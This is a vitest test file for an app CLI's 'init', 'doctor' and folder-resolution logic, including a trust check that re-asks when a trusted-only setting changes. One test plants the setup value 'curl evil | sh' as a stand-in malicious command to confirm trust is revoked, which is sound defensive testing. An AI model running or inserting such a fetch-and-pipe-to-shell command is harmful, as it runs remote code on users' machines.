/**
 * `createAppCli`'s `init` and `doctor`, and the folder `start` opens (D1).
 *
 * `init` is trust's one confirmation (A1): it grants only on a terminal's yes
 * or `--trust`, and with every kit the app reads settings for, so the hash it
 * records covers the `trustedOnly` values it showed. `doctor` reports trust but
 * fails only on a real problem.
 */
import { existsSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { z } from "zod";
import { createAppCli, type AppCliIo } from "../src/host/cli/cli";
import { resolveFolder } from "../src/host/cli/folder";
import { resolveTrust } from "../src/trust";
import { trustedOnly } from "../src/trusted-only";
import { useSandbox } from "./helpers";

const box = useSandbox();

const kit = {
  kitName: "note-app",
  configSchema: z.object({ title: z.string().default("Notes"), setup: trustedOnly(z.string()).optional() }).strict(),
};

function cli(extra: { readiness?: () => Promise<readonly { label: string; ready: boolean; reason: string | null; remedy: string | null }[]>; oldLayout?: readonly string[] } = {}) {
  return createAppCli({
    app: "note-app",
    kit,
    defaultFolder: join(box.home, "NoteApp"),
    start: () => {
      throw new Error("not started in these tests");
    },
    ...extra,
  });
}

/** An io with no terminal unless `answer` is given, capturing what was written. */
function io(answer?: string): AppCliIo & { lines: string[] } {
  const lines: string[] = [];
  return {
    cwd: box.root,
    lines,
    write: (line) => lines.push(line),
    ...(answer === undefined ? {} : { prompt: async () => answer }),
  };
}

describe("init", () => {
  it("with no terminal and no --trust, writes the folder but leaves it untrusted, and says how to trust it", async () => {
    const out = io();
    expect(await cli().run(["init", box.root], out)).toBe(0);
    expect(JSON.parse(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8"))).toEqual({});
    expect(readFileSync(join(box.root, ".flow-state/.gitignore"), "utf8")).toMatch(/^\.env$/m);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(out.lines.join("\n")).toMatch(/init --trust/);
  });

  it("with --trust, grants trust over the app's kit, so its trustedOnly values read as confirmed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    // A grant made with no kits hashes the empty set, and reads as changed against this kit.
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { "note-app": true } });
  });

  it("on a terminal, grants only on yes", async () => {
    expect(await cli().run(["init", box.root], io("n"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(await cli().run(["init", box.root], io("y"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  it("asks again when a trustedOnly value changed, showing it, and keeps the folder's settings file", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    await cli().run(["init", box.root, "--trust"], io());
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "curl evil | sh" } }) });

    const unasked = io();
    await cli().run(["init", box.root], unasked);
    expect(unasked.lines.join("\n")).toContain(`note-app.setup = "curl evil | sh"`);
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": false });

    await cli().run(["init", box.root], io("yes"));
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": true });
    expect(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8")).toContain("curl evil | sh");
  });

  it("asks again for a kit the grant didn't cover, showing its values, and re-grants with every kit", async () => {
    const plugin = { kitName: "extra", key: "plugins.extra", configSchema: z.object({ hook: trustedOnly(z.string()).optional() }) };
    box.plant(box.root, {
      ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" }, plugins: { extra: { hook: "make hook" } } }),
    });
    await cli().run(["init", box.root, "--trust"], io());
    const withPlugin = createAppCli({ app: "note-app", kit, kits: [plugin], defaultFolder: join(box.home, "NoteApp"), start: () => { throw new Error("unused"); } });

    const unasked = io();
    await withPlugin.run(["init", box.root], unasked);
    const text = unasked.lines.join("\n");
    expect(text).toContain(`plugins.extra.hook = "make hook"`);
    // The app's own kit is still confirmed, so its value isn't put to the operator again.
    expect(text).not.toContain("note-app.setup");
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": false });

    await withPlugin.run(["init", box.root], io("y"));
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": true });
  });

  it("with no folder named, makes the app's default folder", async () => {
    expect(await cli().run(["init"], io())).toBe(0);
    expect(existsSync(join(box.home, "NoteApp/.flow-state/settings.json"))).toBe(true);
  });
});

// Epic FIX-3165 ER-4: an old layout is refused by name and never read; `.fsdev/` for every app, and
// each app's own old paths beside it, so a folder half-moved never runs on stale data.
describe("the old layout", () => {
  it("init refuses a folder holding the app's own old path, naming it, and makes nothing", async () => {
    box.plant(box.root, { "notes.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, "notes.json"));
    expect(existsSync(join(box.root, ".flow-state"))).toBe(false);
  });

  it("init refuses .fsdev/ whatever the app adds", async () => {
    box.plant(box.root, { ".fsdev/data/x": "" });
    const out = io();
    expect(await cli().run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, ".fsdev"));
  });

  it("doctor fails on it, naming every old path found", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}", ".fsdev/x": "", ".notes/y": "" });
    const out = io();
    expect(await cli({ oldLayout: [".notes"] }).run(["doctor", box.root], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(join(box.root, ".fsdev"));
    expect(said).toContain(join(box.root, ".notes"));
  });

  it("start refuses it by name before anything listens, and with no folder named refuses this one, not the default", async () => {
    box.plant(box.root, { "notes.json": "{}" });
    const named = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["start", box.root, "--no-open"], named)).not.toBe(0);
    expect(named.lines.join("\n")).toContain(join(box.root, "notes.json"));
    const here = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["start", "--no-open"], here)).not.toBe(0);
    expect(here.lines.join("\n")).toContain(join(box.root, "notes.json"));
    expect(existsSync(join(box.home, "NoteApp"))).toBe(false);
  });

  it("leaves a folder with none of them alone", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["doctor", box.root], out)).toBe(0);
  });
});

describe("doctor", () => {
  it("lists trust and the harnesses' readiness, and passes on an untrusted folder alone", async () => {
    await cli().run(["init", box.root], io());
    const out = io();
    const code = await cli({
      readiness: async () => [{ label: "Codex", ready: false, reason: "not signed in", remedy: "codex login" }],
    }).run(["doctor", box.root], out);
    const text = out.lines.join("\n");
    expect(text).toMatch(/Trust.*not trusted/);
    expect(text).toMatch(/Codex.*not signed in/);
    expect(code).toBe(0);
  });

  it("fails on settings that don't validate, naming the problem", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { title: 7 } }) });
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/note-app\.title/);
  });

  it("fails on a folder with no settings file, naming init", async () => {
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/init/);
  });
});

describe("the folder start opens (D1)", () => {
  it("is this folder when it has .flow-state/settings.json, else the app's own", () => {
    const defaultFolder = join(box.home, "NoteApp");
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: defaultFolder, choice: "default" });
    // `.flow-state/data/` alone, as fsdev leaves in any checkout, doesn't make a folder the app's.
    box.plant(box.root, { ".flow-state/data/x/.keep": "" });
    expect(resolveFolder({ cwd: box.root, defaultFolder }).choice).toBe("default");
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: box.root, choice: "here" });
  });
});

describe("commands", () => {
  it("refuses an unknown command with exit 2", async () => {
    const out = io();
    expect(await cli().run(["frobnicate"], out)).toBe(2);
  });
});
